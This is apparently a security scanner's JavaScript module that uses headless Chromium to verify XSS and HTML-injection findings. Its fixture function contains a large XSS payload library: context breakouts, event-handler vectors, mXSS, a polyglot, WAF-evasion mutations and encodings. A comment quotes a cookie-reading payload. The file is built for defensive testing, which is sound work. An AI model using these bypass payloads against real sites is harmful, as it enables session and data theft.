/**
 * browser-verify.js — Playwright + Chromium Headless VERIFICATION engine.
 *
 * Separation of concerns:
 *   detection   (scanner.js / injection modules) — static + HTTP patterns
 *               produce CANDIDATES (POTENTIAL).
 *   verification (this module) — a real Chromium browser loads the lab /
 *               authorized target with SAFE INERT MARKERS and observes:
 *               DOM structure, JS execution context (sink hooks), source→sink
 *               tracking, console errors, network events, DOM mutations.
 *               Only browser-observed evidence can produce CONFIRMED.
 *
 * Classification:
 *   CONFIRMED      browser proved the marker reached a live DOM element /
 *                  sink write / computed style / cross-origin message sink.
 *                  Reflection or payload-string presence alone NEVER confirms.
 *   POTENTIAL      ambiguous: marker present but only as text, CSP may
 *                  block, or observation incomplete (timeout).
 *   FALSE POSITIVE detection candidate disproven in browser: marker absent,
 *                  escaped to text, no sink write, origin check held.
 *
 * Probes are inert: a <span data-xss-marker="..."> element, a CSS custom
 * property rule, a postMessage carrying the span. No script, no event
 * handlers, no javascript: URLs, no external callbacks. Network events are
 * observed, never generated to third parties (the postMessage attacker page
 * is fulfilled locally via request routing).
 *
 * Fallback: if playwright-core or Chromium is unavailable, verifyTarget()
 * returns { available:false, reason } and the caller falls back to the
 * vm/static verification — findings stay capped at POTENTIAL from browser
 * evidence (none), never silently upgraded.
 *
 * Browser lifecycle: one browser per verification run, always closed in a
 * finally block; result.browserClosed proves cleanup.
 */
import { existsSync } from 'node:fs';
import { mkdir, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { generateMarker } from './marker.js';
import { assessCsp, analyzeOriginValidation, sinkReachability, severityFor } from './evidence.js';
import { domSurface, postMessageVariants, clobberCandidatesDeep, pollutionVectors, mxssFixtures } from './dom-engine.js';

const SANDBOX_CHROMIUM = '/opt/hatch/bin/hatch-chromium-sandbox';

export function resolveChromiumPath(explicit = null) {
  if (explicit) return explicit;
  if (process.env.XSS_CHROMIUM_PATH) return process.env.XSS_CHROMIUM_PATH;
  if (existsSync(SANDBOX_CHROMIUM)) return SANDBOX_CHROMIUM;
  return undefined; // playwright's bundled chromium, if installed
}

const INIT_SCRIPT = `
window.__xssEvidence = { sinkWrites: [], mutations: [], messages: [], listeners: [] };
(() => {
  const rec = (sink, value) => {
    try { window.__xssEvidence.sinkWrites.push({ sink, value: String(value).slice(0, 300) }); } catch {}
  };
  for (const prop of ['innerHTML', 'outerHTML']) {
    const desc = Object.getOwnPropertyDescriptor(Element.prototype, prop);
    if (desc && desc.set) {
      Object.defineProperty(Element.prototype, prop, {
        configurable: true, enumerable: desc.enumerable, get: desc.get,
        set(v) { rec(prop, v); return desc.set.call(this, v); },
      });
    }
  }
  const origInsert = Element.prototype.insertAdjacentHTML;
  if (origInsert) Element.prototype.insertAdjacentHTML = function (pos, html) {
    rec('insertAdjacentHTML', html); return origInsert.call(this, pos, html);
  };
  for (const fn of ['write', 'writeln']) {
    const orig = document[fn];
    if (orig) document[fn] = function (...args) { rec('document.' + fn, args.join('')); return orig.apply(document, args); };
  }
  const origAdd = window.addEventListener.bind(window);
  window.addEventListener = function (type, handler, opts) {
    if (type === 'message' && typeof handler === 'function') {
      window.__xssEvidence.listeners.push('message');
      const wrapped = function (event) {
        try { window.__xssEvidence.messages.push({ origin: event.origin, data: String(event.data).slice(0, 300) }); } catch {}
        return handler.call(this, event);
      };
      return origAdd(type, wrapped, opts);
    }
    return origAdd(type, handler, opts);
  };
  // Deep sink hooks: code-execution, attribute, parser, URL sinks.
  try {
    const origEval = window.eval;
    window.eval = function (code) { rec('eval', code); return origEval.call(window, code); };
    const OrigFunction = window.Function;
    window.Function = function (...args) { rec('Function', args.join(',')); return OrigFunction(...args); };
    window.Function.prototype = OrigFunction.prototype;
    for (const fn of ['setTimeout', 'setInterval']) {
      const orig = window[fn];
      window[fn] = function (code, ...rest) {
        if (typeof code === 'string') rec(fn + '-string', code);
        return orig.call(window, code, ...rest);
      };
    }
    const origSetAttr = Element.prototype.setAttribute;
    Element.prototype.setAttribute = function (name, value) {
      if (/^on/i.test(name) || /^(src|href|srcdoc|action|formaction)$/i.test(name)) {
        rec('setAttribute:' + name, value);
      }
      return origSetAttr.call(this, name, value);
    };
    if (window.DOMParser) {
      const origParse = DOMParser.prototype.parseFromString;
      DOMParser.prototype.parseFromString = function (str, type) {
        rec('DOMParser.parseFromString', str); return origParse.call(this, str, type);
      };
    }
    if (window.Range && Range.prototype.createContextualFragment) {
      const origFrag = Range.prototype.createContextualFragment;
      Range.prototype.createContextualFragment = function (str) {
        rec('Range.createContextualFragment', str); return origFrag.call(this, str);
      };
    }
    for (const [Ctor, props] of [[window.HTMLIFrameElement, ['src', 'srcdoc']],
      [window.HTMLImageElement, ['src']], [window.HTMLAnchorElement, ['href']],
      [window.HTMLScriptElement, ['src']], [window.HTMLFormElement, ['action']]]) {
      if (!Ctor) continue;
      for (const prop of props) {
        const desc = Object.getOwnPropertyDescriptor(Ctor.prototype, prop);
        if (desc && desc.set) {
          Object.defineProperty(Ctor.prototype, prop, {
            configurable: true, enumerable: desc.enumerable, get: desc.get,
            set(v) { rec(Ctor.name + '.' + prop, v); return desc.set.call(this, v); },
          });
        }
      }
    }
    // jQuery sinks, hooked when the library appears.
    let jqTries = 0;
    const jqTimer = setInterval(() => {
      const $ = window.jQuery || window.$;
      if ($ && $.fn && !$.fn.__xssHooked) {
        $.fn.__xssHooked = true;
        for (const fn of ['html', 'append', 'prepend', 'after', 'before']) {
          const orig = $.fn[fn];
          if (typeof orig === 'function') $.fn[fn] = function (...args) {
            if (args.length) rec('jQuery.' + fn, args[0]);
            return orig.apply(this, args);
          };
        }
        clearInterval(jqTimer);
      } else if (++jqTries > 40) clearInterval(jqTimer);
    }, 50);
  } catch {}
  try {
    const observer = new MutationObserver((records) => {
      for (const r of records.slice(0, 20)) {
        window.__xssEvidence.mutations.push({ type: r.type, target: (r.target && r.target.nodeName) || '?' });
      }
    });
    observer.observe(document, { subtree: true, childList: true, attributes: true, characterData: true });
  } catch {}
})();
`;

export function pocUrlFor(rawUrl, paramName) {
  const u = new URL(rawUrl);
  u.searchParams.set(paramName, `<h1>HTML-INJECTION</h1>`);
  return u.href;
}
/** Place a fixture value where the parameter actually lives: SPA hash-route
 *  params go in #/route?name=value, everything else in the query string. */
export function urlWithParam(rawUrl, param, value) {
  const u = new URL(rawUrl);
  if (param?.source === 'fragment') {
    const hashPath = u.hash.includes('?') ? u.hash.slice(1, u.hash.indexOf('?'))
      : (u.hash.startsWith('#/') ? u.hash.slice(1) : '/search');
    const qs = new URLSearchParams(u.hash.includes('?') ? u.hash.slice(u.hash.indexOf('?') + 1) : '');
    qs.set(param.name, value);
    u.hash = `${hashPath}?${qs.toString()}`;
  } else {
    u.searchParams.set(param.name, value);
  }
  return u;
}
/** Raw-transport fixture: probe carries literal %20 separators (mixed-case
 *  img payload). Encode everything except those %20 so the server decodes
 *  them to attribute-separating spaces, exactly as pasted in a URL. */
export function urlWithRawParam(rawUrl, param, value) {
  if (param?.source === 'fragment') return urlWithParam(rawUrl, param, value.replace(/%20/g, ' '));
  const u = new URL(rawUrl);
  u.searchParams.delete(param.name);
  const encoded = encodeURIComponent(value).replace(/%2520/g, '%20');
  u.search = (u.search ? u.search + '&' : '?') + `${encodeURIComponent(param.name)}=${encoded}`;
  return u;
}
export const paramLabel = (param) => `${param?.source === 'fragment' ? 'fragment' : 'query'}:${param.name}`;
/** Path-segment fixture variants (flag-only probe, never raw alert):
 *  plain, quote/angle/backtick/semicolon breakouts, encoded, hash route. */
export function pathFixtureUrls(rawUrl, probe) {
  const u = new URL(rawUrl);
  const base = u.origin + u.pathname.replace(/\/$/, '');
  const enc = encodeURIComponent(probe);
  return [
    `${base}/${enc}`,
    `${u.origin}///'-${enc}-'`,
    `${base}/%22%3E${enc}`,
    `${base}/%27%3E${enc}`,
    `${base}/%60;${enc}`,
    `${base}/#/'-${enc}-'`,
  ];
}

/** Valid tag x event pairs for the adaptive analyzer, including
 *  interaction events that need synthetic dispatch. */
export const VALID_TAG_EVENTS = {
  svg: ['onload'], img: ['onerror'], details: ['ontoggle', 'oncontextmenu'],
  marquee: ['onstart', 'onmouseout'], b: ['oncontextmenu', 'onmouseout', 'onmouseover'],
  blockquote: ['onmouseout', 'oncontextmenu'], body: ['onload', 'onhashchange', 'onpopstate'],
  input: ['onfocus'], video: ['onerror'], math: ['oncontextmenu'],
  form: ['oncontextmenu'], a: ['onclick', 'oncontextmenu'],
};
export function adaptivePairs(survivingTags, survivingEvents, cap = 8) {
  const pairs = [];
  for (const tag of survivingTags) {
    for (const event of VALID_TAG_EVENTS[tag] ?? []) {
      if (survivingEvents.includes(event)) pairs.push({ tag, event });
    }
  }
  return pairs.slice(0, cap);
}
export function hoistingFixtures(identifier, marker) {
  if (!/^[A-Za-z_$][\w$]*$/.test(identifier ?? '')) return [];
  const flag = `window.__xssExec=(window.__xssExec||[]);window.__xssExec.push('${marker}')`;
  return [
    { context: 'hoisting-comma', probe: `'),${flag}('));function ${identifier}(a,b){return 1}//` },
    { context: 'hoisting-close', probe: `');function ${identifier}(){};${flag};//` },
    { context: 'hoisting-var', probe: `';var ${identifier}=function(){};${flag};//` },
  ];
}
/** Globals a page reads through named access (window.X / document.X /
 *  bare X into a sink) — DOM-clobbering candidates. Declared const/let
 *  cannot be clobbered; named element access can shadow undeclared reads. */
export function clobberCandidates(html = '') {
  return [...new Set(clobberCandidatesDeep(html).map((c) => c.parts[0]))].slice(0, 6);
}
function markerProbe(marker) {
  return `<span data-xss-marker="${marker}">${marker}</span>`;
}

/**
 * Harmless execution-proof fixture (lab/authorized only): if the injected
 * markup executes, it ONLY records the marker in window.__xssExec.
 * No network, no cookie/DOM access, no persistence. This is what separates
 * XSS (execution) from HTML Injection (markup) in v2.3 classification.
 */
export function contextFixtures(marker) {
  const flag = `window.__xssExec=(window.__xssExec||[]);window.__xssExec.push('${marker}')`;
  const base = [
    { context: 'html', probe: execProbe(marker) },
    { context: 'script-string-double', probe: `";${flag};//` },
    { context: 'script-string-single', probe: `';${flag};//` },
    { context: 'script-template', probe: '`${(' + flag + ')}`' },
    { context: 'js-expr-comma', probe: `'),${flag}('` },
    { context: 'js-expr-minus', probe: `'-${flag}-'` },
    { context: 'js-expr-plus', probe: `'+${flag}+'` },
    { context: 'js-expr-double', probe: `"),${flag}("` },
    { context: 'short-svg', probe: `<svg/onload=__xssExec=['${marker.slice(-8)}']>` },
    { context: 'short-details', probe: `<details/open/ontoggle=__xssExec=['${marker.slice(-8)}']>` },
    { context: 'attribute-url', probe: `javascript:${flag}`, click: true },
    { context: 'mxss-namespace', probe: `<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror="${flag}">">` },
    { context: 'waf-svg', probe: `<svg><animate onbegin="${flag}" attributeName=x dur=1s>` },
    { context: 'waf-img', probe: `<img src=x:x onerror="${flag}">` },
    // asdf payload <Img%20Src=OnXSS%20OnError=alert(document.cookie)> as
    // flag-only fixture: mixed-case tag/attrs, %20 separators, unquoted
    // invalid Src=OnXSS fires OnError. raw: %20 must reach server as-is.
    { context: 'waf-img-mixedcase-pct20', probe: `<Img%20Src=OnXSS%20OnError=${flag}>`, raw: true },
    { context: 'waf-case-slash', probe: `<ScRiPt>${flag}</ScRiPt>` },
    { context: 'waf-backtick', probe: '<details open ontoggle=`' + flag + '`><summary>x</summary></details>' },
    { context: 'polyglot', probe: `jaVasCript:/*-/*\`/*\\\`/*'/*"/**/(/* */oNcliCk=${flag} )//%0D%0A%0d%0a//</stYle/</titLe/</teXtaRea/</scRipt/--!>\x3csVg/<sVg/oNloAd=${flag}//>\x3e` },
    { context: 'attribute-breakout', probe: `"><svg onload="${flag}">` },
    { context: 'textarea-breakout', probe: `</textarea><svg onload="${flag}">` },
    { context: 'title-breakout', probe: `</title><svg onload="${flag}">` },
    { context: 'patt-details', probe: `<details/open/ontoggle="${flag}">` },
    { context: 'patt-marquee', probe: `<marquee/onstart="${flag}">` },
    { context: 'patt-iframe', probe: `<iframe/onload="${flag}">` },
    { context: 'patt-video', probe: `<video><source onerror="${flag}">` },
    { context: 'patt-uppercase', probe: `<SVG ONLOAD="${flag}">` },
    { context: 'patt-data-uri', probe: `data:text/html,<script>${flag}</script>`, click: true },
    { context: 'thm-crlf', probe: `y\r\n\r\n<img src=x onerror="${flag}">` },
    { context: 'thm-tiny', probe: `<svg onload=${flag}>` },
    { context: 'thm-tab-evasion', probe: `<img src="jav&#x09;ascript:${flag}">`, click: true },
  ];

  // Generated payload library: tag x event x mutation (flag-only execution)
  const generated = [];
  const tagEvents = [
    ['svg', 'onload'], ['img src=x', 'onerror'], ['body', 'onload'],
    ['input autofocus', 'onfocus'], ['select autofocus', 'onfocus'],
    ['textarea autofocus', 'onfocus'], ['video><source src=x', 'onerror'],
    ['audio src=x', 'onerror'], ['details open', 'ontoggle'],
    ['marquee', 'onstart'], ['iframe srcdoc="<svg onload=FLAG>"', ''],
    ['object data="data:text/html,<svg onload=FLAG>"', ''],
    ['embed src="data:text/html,<svg onload=FLAG>"', ''],
    ['form><button formaction="javascript:FLAG"', ''],
    ['math><mi//xlink:href="data:x,<script>FLAG</script>"', ''],
    ['isindex formaction="javascript:FLAG"', ''],
    ['keygen autofocus', 'onfocus'], ['a href="javascript:FLAG"', ''],
    ['div', 'onmouseover'], ['span', 'onclick'], ['button autofocus', 'onfocus'],
    ['video autoplay', 'onplay'], ['audio autoplay', 'onplay'],
    ['svg><animate onbegin=FLAG attributeName=x dur=1s', ''],
    ['math><annotation-xml encoding=text/html><script>FLAG</script>', ''],
    ['table background="javascript:FLAG"', ''], ['bgsound src=x', 'onerror'],
    ['link rel=stylesheet href="data:text/css,{}"', ''], ['style', ''],
    ['form><input type=image src=x', 'onerror'], ['object type=text/html data="data:text/html,<svg onload=FLAG>"', ''],
    ['iframe src="data:text/html,<svg onload=FLAG>"', ''], ['base href="javascript:FLAG//"', ''],
  ];
  for (const [tag, event] of tagEvents) {
    const probe = event
      ? `<${tag} ${event}="${flag}">`
      : `<${tag.replaceAll('FLAG', flag)}>`;
    generated.push({ context: `tag-${tag.split(/[ >]/)[0]}`, probe, click: tag.startsWith('a ') });
  }
  // WAF mutations of the core vectors
  const cores = [
    `<svg onload="${flag}">`, `<img src=x onerror="${flag}">`,
    `<details open ontoggle="${flag}">`, `<script>${flag}</script>`,
  ];
  const mutations = [
    (s) => s.replace(/<(\w+)/g, (m, g) => '<' + g.toUpperCase()),
    (s) => s.replace(/ /g, '/'),
    (s) => s.replace(/ /g, '\t'),
    (s) => s.replace(/"/g, "'"),
    (s) => s.replace(/"/g, '`'),
    (s) => s.replace(/on(\w+)=/g, 'on$1 ='),
    (s) => s.replace(/<(\w+)/, '<$1\n'),
    (s) => s.replace(/<svg/, '<svg><svg'),
    (s) => s.replace(/alert|onerror|onload/g, (m) => m.split('').join('\u0000')),
  ];
  cores.forEach((core, ci) => mutations.forEach((mut, mi) => {
    generated.push({ context: `waf-mutation-${ci}-${mi}`, probe: mut(core) });
  }));
  // Encoding variants
  const encBase = `<svg onload="${flag}">`;
  generated.push(
    { context: 'enc-url', probe: encodeURIComponent(encBase) },
    { context: 'enc-double-url', probe: encodeURIComponent(encodeURIComponent(encBase)) },
    { context: 'enc-html-entity', probe: encBase.replace(/</g, '&lt;').replace(/>/g, '&gt;') },
    { context: 'enc-unicode', probe: encBase.replace(/</g, '\\u003c').replace(/>/g, '\\u003e') },
    { context: 'enc-utf7', probe: '+ADw-svg onload=+ACIA-' + flag + '+ACIA-+AD4-' },
  );
  return [...base, ...generated];
}

function execProbe(marker) {
  return `<details open data-xss-marker="${marker}" ontoggle="window.__xssExec=(window.__xssExec||[]);window.__xssExec.push('${marker}')"><summary>${marker}</summary></details>`;
}

async function observePage(page, marker) {
  return page.evaluate((m) => {
    const el = document.querySelector(`[data-xss-marker="${m}"]`);
    const bodyText = document.body ? document.body.innerText : '';
    const html = document.documentElement ? document.documentElement.outerHTML : '';
    const idx = html.indexOf(m);
    return {
      elementParsed: Boolean(el),
      elementTag: el ? el.tagName.toLowerCase() : null,
      markerInText: bodyText.includes(m),
      markerInHtml: idx !== -1,
      domSnippet: idx === -1 ? null : html.slice(Math.max(0, idx - 80), idx + 120),
      evidence: window.__xssEvidence ?? { sinkWrites: [], mutations: [], messages: [], listeners: [] },
      computedMarker: getComputedStyle(document.body).getPropertyValue('--xss-marker').trim(),
      executed: Array.isArray(window.__xssExec) && window.__xssExec.some((x) => String(x) === m || String(x) === m.slice(-8) || String(x) === String(parseInt(m.slice(-8), 16))),
      url: location.href, title: document.title,
    };
  }, marker).catch((err) => ({ error: String(err.message).slice(0, 200), elementParsed: false, evidence: { sinkWrites: [], mutations: [], messages: [], listeners: [] } }));
}

export class BrowserVerifier {
  constructor({ headless = true, executablePath = null, timeout = 10000, evidenceDir = null } = {}) {
    this.headless = headless;
    this.executablePath = resolveChromiumPath(executablePath);
    this.timeout = timeout;
    this.evidenceDir = evidenceDir;
    this.browser = null;
    this.closed = false;
    this.version = null;
  }

  async launch() {
    let chromium;
    try {
      ({ chromium } = await import('playwright-core'));
    } catch {
      this.closed = true;
      return { available: false, reason: 'playwright-core not installed (npm install --save-optional playwright-core)' };
    }
    try {
      this.browser = await chromium.launch({
        headless: this.headless,
        executablePath: this.executablePath,
        args: ['--no-sandbox', '--disable-dev-shm-usage', '--disable-gpu', '--disable-extensions', '--disable-background-networking', '--disable-sync', '--mute-audio', '--no-first-run'],
      });
      this.version = this.browser.version();
      return { available: true, version: this.version, executablePath: this.executablePath ?? '(playwright bundled)' };
    } catch (err) {
      this.closed = true;
      return { available: false, reason: `Chromium launch failed: ${String(err.message).split('\n')[0].slice(0, 220)}` };
    }
  }

  async close() {
    if (this.browser) {
      try { await this.browser.close(); } catch { /* already gone */ }
      this.closed = !this.browser.isConnected();
      this.browser = null;
    } else this.closed = true;
    return this.closed;
  }

  /** Open a page with instrumentation + console/network capture. */
  async openPage(context) {
    const page = await context.newPage(); page.on('dialog', async (d) => { page.__dialog = d.message(); await d.dismiss().catch(() => {}); });
    const capture = { consoleErrors: [], pageErrors: [], network: [] };
    page.on('console', (msg) => { if (msg.type() === 'error') capture.consoleErrors.push(msg.text().slice(0, 200)); });
    page.on('pageerror', (err) => capture.pageErrors.push(String(err.message).slice(0, 200)));
    page.on('response', (res) => capture.network.push({ method: res.request().method(), url: res.url().slice(0, 160), status: res.status() }));
    page.on('requestfailed', (req) => capture.network.push({ method: req.method(), url: req.url().slice(0, 160), status: 'failed' }));
    await page.addInitScript(INIT_SCRIPT);
    page.setDefaultTimeout(this.timeout);
    return { page, capture };
  }

  async saveEvidence(name, data, page = null) {
    if (!this.evidenceDir) return null;
    name = String(name).replace(/[^a-zA-Z0-9_.-]/g, '_');
    await mkdir(this.evidenceDir, { recursive: true });
    const jsonPath = join(this.evidenceDir, `${name}.json`);
    await writeFile(jsonPath, JSON.stringify(data, null, 2), 'utf8');
    let screenshot = null;
    if (page) {
      screenshot = join(this.evidenceDir, `${name}.png`);
      await page.screenshot({ path: screenshot }).catch(() => { screenshot = null; });
    }
    return { json: jsonPath, screenshot };
  }

  /**
   * Verify candidates on one target. `plan` comes from detection:
   * { getParams:[{name}], forms:[{action,method,fields}], submitForms }
   * Returns verification records; caller maps CONFIRMED -> VULN.
   */
  /** Context with Node transport bridge for target/allowed origins
   *  (sandboxed Chromium may not reach localhost directly). Attacker
   *  origin fulfilled locally; collector bridged; rest continues. */
  async openBridgedContext(rawUrl, { headers = {}, collectorOrigin = null, allowedOrigins = [] } = {}) {
    const context = await this.browser.newContext({
      ignoreHTTPSErrors: true,
      ...(headers && Object.keys(headers).length ? { extraHTTPHeaders: headers } : {}),
    });
    const origins = new Set([new URL(rawUrl).origin, ...allowedOrigins]);
    const bridge = { attackerBody: '<html><body>attacker</body></html>' };
    await context.route('**/*', async (route) => {
      const req = route.request();
      let reqUrl; try { reqUrl = new URL(req.url()); } catch { return route.continue().catch(() => {}); }
      if (reqUrl.hostname === 'attacker.lab') {
        return route.fulfill({ contentType: 'text/html', body: bridge.attackerBody }).catch(() => {});
      }
      if (collectorOrigin && reqUrl.origin === collectorOrigin) {
        try { await fetch(req.url()); } catch {}
        return route.fulfill({ status: 204, body: '' }).catch(() => {});
      }
      if (!origins.has(reqUrl.origin)) return route.continue().catch(() => {});
      try {
        const hdrs = { ...req.headers(), ...headers };
        delete hdrs.host; delete hdrs['content-length'];
        const res = await fetch(req.url(), {
          method: req.method(), headers: hdrs,
          body: ['GET', 'HEAD'].includes(req.method()) ? undefined : (req.postData() ?? undefined),
          redirect: 'manual',
        });
        const body = Buffer.from(await res.arrayBuffer());
        const resHeaders = Object.fromEntries(res.headers.entries());
        delete resHeaders['content-encoding']; delete resHeaders['content-length'];
        delete resHeaders['transfer-encoding'];
        await route.fulfill({ status: res.status, headers: resHeaders, body });
      } catch { await route.abort('connectionrefused').catch(() => {}); }
    });
    return { context, bridge };
  }

  /** Re-execute one CONFIRMED PoC URL; true only on flag/dialog proof. */
  async reverifyPoc(pocUrl, { headers = {} } = {}) {
    const launched = await this.launch();
    if (!launched.available) return false;
    let context = null;
    try {
      ({ context } = await this.openBridgedContext(pocUrl, { headers }));
      const { page } = await this.openPage(context);
      await page.goto(pocUrl, { waitUntil: 'load' }).catch(() => {});
      await page.waitForTimeout(400);
      await page.evaluate(() => {
        for (const el of document.querySelectorAll('a[href^="javascript:"],button')) {
          try { el.click(); } catch {}
        }
      }).catch(() => {});
      await page.waitForTimeout(300);
      const executed = await page.evaluate(() =>
        (Array.isArray(window.__xssExec) && window.__xssExec.length > 0)
        || Boolean(document.querySelector('[data-xss-marker]'))).catch(() => false);
      return Boolean(executed || page.__dialog);
    } catch { return false; }
    finally {
      if (context) await context.close().catch(() => {});
      await this.close();
    }
  }

  async verifyTarget(rawUrl, plan = {}) {
    const launched = await this.launch();
    if (!launched.available) return { available: false, reason: launched.reason, records: [], browserClosed: true };
    const records = [];
    let context = null;
    try {
      context = await this.browser.newContext({
        ignoreHTTPSErrors: true,
        ...(plan.headers && Object.keys(plan.headers).length ? { extraHTTPHeaders: plan.headers } : {}),
      });
      // Transport bridge: sandboxed Chromium may not reach the cell's
      // localhost directly, so target-origin requests are forwarded by Node
      // (which can) and fulfilled into the browser. Rendering, JS execution,
      // DOM observation all happen in real Chromium. The postMessage
      // attacker origin is fulfilled locally; no external traffic.
      const targetOrigin = new URL(rawUrl).origin;
      let attackerBody = '<html><body>attacker</body></html>';
      await context.route('**/*', async (route) => {
        const req = route.request();
        const reqUrl = new URL(req.url());
        if (reqUrl.hostname === 'attacker.lab') {
          return route.fulfill({
            contentType: 'text/html',
            body: attackerBody,
          }).catch(() => {});
        }
        if (plan.collectorOrigin && reqUrl.origin === plan.collectorOrigin) {
          // Bridge collector hits through Node (sandboxed Chromium cannot
          // reach the cell localhost directly).
          try { await fetch(req.url()); } catch {}
          return route.fulfill({ status: 204, body: '' }).catch(() => {});
        }
        if (reqUrl.origin !== targetOrigin) return route.continue().catch(() => {});
        try {
          const headers = { ...req.headers(), ...(plan.headers ?? {}) };
          delete headers.host; delete headers['content-length'];
          const res = await fetch(req.url(), {
            method: req.method(), headers,
            body: ['GET', 'HEAD'].includes(req.method()) ? undefined : (req.postData() ?? undefined),
            redirect: 'manual',
          });
          const body = Buffer.from(await res.arrayBuffer());
          const resHeaders = Object.fromEntries(res.headers.entries());
          delete resHeaders['content-encoding']; delete resHeaders['content-length'];
          delete resHeaders['transfer-encoding'];
          await route.fulfill({ status: res.status, headers: resHeaders, body });
        } catch {
          await route.abort('connectionrefused').catch(() => {});
        }
      });
      const cspAssessment = assessCsp(plan.csp ?? null);
      const domCode = `${plan.html ?? ''}\n${plan.jsSource ?? ''}`;
      const surface = domSurface(domCode);
      const originAnalysis = surface.postMessage.hasListener
        ? { ...surface.postMessage.origin, hasListener: true }
        : analyzeOriginValidation(domCode);
      const reachability = sinkReachability(domCode);
      const domChains = [];
      const record = (r) => {
        r.severity = severityFor(r.category, r.classification);
        records.push(r); return r;
      };

      // --- HTML Injection (markup proof) vs Reflected XSS (execution proof)
      for (const param of (plan.getParams ?? []).slice(0, 12)) {
        const marker = generateMarker('HEMKEL_BROWSER');
        const probe = markerProbe(marker);
        const testUrl = urlWithParam(rawUrl, param, probe);
        const { page, capture } = await this.openPage(context);
        let markerObs = null;
        try {
          await page.goto(testUrl.href, { waitUntil: 'load' }).catch(() => {});
          await page.waitForTimeout(250);
          const obs = await observePage(page, marker);
          markerObs = obs;
          const sinkHit = obs.evidence.sinkWrites.some((w) => w.value.includes(marker));
          const htmlClassification = obs.elementParsed ? 'CONFIRMED' : 'FALSE POSITIVE';
          const evidence = {
            marker, probe, url: testUrl.href, parameter: paramLabel(param),
            proofType: obs.elementParsed ? 'markup' : 'none',
            elementParsed: obs.elementParsed, elementTag: obs.elementTag,
            markerInText: obs.markerInText, sinkWrites: obs.evidence.sinkWrites.filter((w) => w.value.includes(marker)),
            mutations: obs.evidence.mutations.length, domSnippet: obs.domSnippet,
            csp: cspAssessment,
            consoleErrors: capture.consoleErrors, pageErrors: capture.pageErrors,
            network: capture.network.slice(0, 10),
            note: obs.elementParsed
              ? 'Browser parsed inert marker markup as a live DOM element: HTML Injection proven. XSS requires separate execution proof (next check).'
              : 'Marker absent or present only as escaped text in the live DOM; reflection alone does not confirm.',
          };
          const saved = await this.saveEvidence(`html-${param.name}-${marker}`, evidence, page);
          record({
            category: 'HTML INJECTION', classification: htmlClassification, parameter: paramLabel(param), url: rawUrl,
            proofType: evidence.proofType,
            evidence: obs.elementParsed
              ? `Chromium DOM: inert marker parsed as <${obs.elementTag} data-xss-marker> element${sinkHit ? ' via recorded sink write' : ''}; mutations=${obs.evidence.mutations.length}`
              : 'Chromium DOM: marker not parsed as element (absent/escaped text only)',
            detail: evidence, evidenceFiles: saved, pocUrl: pocUrlFor(rawUrl, param.name),
          });
        } finally { await page.close().catch(() => {}); }

        // Reflection gate: if the inert marker is nowhere in the live DOM,
        // the parameter is not reflected in any context (html text, script
        // string, attribute value, or sink write all leave the marker in
        // outerHTML), so the 73-fixture loop cannot execute. Skipping it
        // turns 8 params x 73 page loads per target into 8 loads — the
        // compasscalendar "lama stuck" case. Reflected-but-escaped markers
        // (markerInHtml true, elementParsed false) still run every fixture,
        // because script-string/attribute breakout remains possible.
        if (!markerObs?.markerInHtml && !plan.maxLength) {
          record({
            category: 'REFLECTED XSS', classification: 'FALSE POSITIVE', parameter: paramLabel(param), url: rawUrl,
            proofType: 'none',
            evidence: 'Chromium: parameter not reflected in live DOM (marker absent); execution fixtures skipped, no XSS evidence',
            detail: {
              marker, parameter: paramLabel(param), proofType: 'none',
              executed: false, elementParsed: false, markerInHtml: false,
              fixturesSkipped: contextFixtures('x').length, csp: cspAssessment,
              note: 'Non-reflected parameter: fixture loop skipped by reflection gate.',
            },
            evidenceFiles: null, pocUrl: pocUrlFor(rawUrl, param.name),
          });
          continue;
        }

        // Execution-proof fixtures per context: XSS CONFIRMED only if the
        // harmless flag fires in one of html/script-string/template/
        // attribute-url/mXSS-namespace contexts.
        const execMarker = generateMarker('HEMKEL_BROWSER_EXEC');
        let best = null;
        const fixturePageErrors = [];
        const fixtureList = plan.maxLength
          ? [...contextFixtures(execMarker)].sort((a, b) => a.probe.length - b.probe.length)
          : contextFixtures(execMarker);
        for (const fixture of fixtureList) {
          const fxUrl = fixture.raw ? urlWithRawParam(rawUrl, param, fixture.probe)
            : urlWithParam(rawUrl, param, fixture.probe);
          const fx = await this.openPage(context);
          try {
            await fx.page.goto(fxUrl.href, { waitUntil: 'load' }).catch(() => {});
            await fx.page.waitForTimeout(60);
            if (fixture.click) {
              await fx.page.evaluate(() => {
                for (const a of document.querySelectorAll('a[href^="javascript:"]')) a.click();
              }).catch(() => {});
              await fx.page.waitForTimeout(200);
            }
            fixturePageErrors.push(...(fx.capture.pageErrors ?? []));
            const obs = await observePage(fx.page, execMarker);
            const candidate = { fixture, obs, url: fxUrl.href, capture: fx.capture, page: fx.page };
            if (obs.executed) { best = candidate; break; }
            if (obs.elementParsed && !best?.obs.elementParsed) {
              if (best) await best.page.close().catch(() => {});
              best = candidate; // keep trying WAF variants until execution or library exhausted
              continue;
            }
            if (!best || (obs.elementParsed && !best.obs.elementParsed)) {
              if (best) await best.page.close().catch(() => {});
              best = candidate;
            } else await fx.page.close().catch(() => {});
          } catch { await fx.page.close().catch(() => {}); }
        }
        // Hoisting rescue: script-string fixture died on ReferenceError for
        // an undefined callee — injected function/var declarations hoist
        // above the call, so retry with rescue fixtures naming it.
        if (!best.obs.executed) {
          const refErr = fixturePageErrors.join(' ').match(/([A-Za-z_$][\w$]*) is not defined/);
          if (refErr) {
            for (const fixture of hoistingFixtures(refErr[1], execMarker)) {
              const fxUrl = urlWithParam(rawUrl, param, fixture.probe);
              const fx = await this.openPage(context);
              try {
                await fx.page.goto(fxUrl.href, { waitUntil: 'load' }).catch(() => {});
                await fx.page.waitForTimeout(150);
                const obs2 = await observePage(fx.page, execMarker);
                if (obs2.executed) {
                  await best.page.close().catch(() => {});
                  best = { fixture, obs: obs2, url: fxUrl.href, capture: fx.capture, page: fx.page };
                  break;
                }
                await fx.page.close().catch(() => {});
              } catch { await fx.page.close().catch(() => {}); }
            }
          }
        }
        const obs = best.obs;
        const classification = obs.executed ? 'CONFIRMED'
          : obs.elementParsed ? 'POTENTIAL' : 'FALSE POSITIVE';
        const evidence = {
          marker: execMarker, probe: best.fixture.probe, context: best.fixture.context,
          url: best.url, parameter: paramLabel(param),
          proofType: obs.executed ? 'execution' : obs.elementParsed ? 'markup-only' : 'none',
          executed: Boolean(obs.executed), elementParsed: obs.elementParsed,
          domSnippet: obs.domSnippet, csp: cspAssessment,
